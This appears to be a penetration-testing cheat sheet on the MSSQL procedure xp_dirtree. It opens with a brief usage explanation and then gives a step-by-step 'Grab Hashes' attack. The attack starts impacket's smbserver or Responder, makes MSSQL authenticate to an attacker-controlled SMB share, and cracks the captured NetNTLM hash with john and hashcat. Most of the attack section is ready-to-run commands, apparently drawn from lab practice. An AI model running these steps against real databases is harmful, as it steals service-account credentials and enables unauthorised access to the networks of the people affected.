# XP_DirTree

- mssql stored procedure
- Can be abused to capture hashes if it has been enabled for PUBLIC
- Can also be used in SQLi situations to list files to retrieve
- `master.sys.xp_dirtree`
- displays a list of every folder, subfolder and file for a path you give it 

```
EXEC master.sys.xp_dirtree 'D:\folder',0,1;
```

- Directory - what you want to search
- depth - how many subfolder levels to display (default 0)
- File - 1 displays files, 0 (default) will not

# Attack - Grab Hashes

- Start smbserver.py from impacket

```
python smbserver.py -smb2support myshare /Impacket
```

- Or run responder 

```
responder -I interface 
```

- Cause MSSQL to connect to a remote fiule share. This will cause the service running MSSQL to authenticate to the share and we capture the hash using smbserver or responder

```
EXEC master.sys.xp_dirtree '\\xxx.xxx.xxx.xxx\myshare',1,1
```

- Try and crack the hash 

```
john --wordlist=/path/to/share/list.txt mssql.hash
hashcat -m 5600 mssql.hash -o pass.txt /path/to/share/list.txt --force 
```

### Resources

<https://www.patrickkeisler.com/2012/11/how-to-use-xpdirtree-to-list-all-files.html>

<https://0xrick.github.io/hack-the-box/querier/>



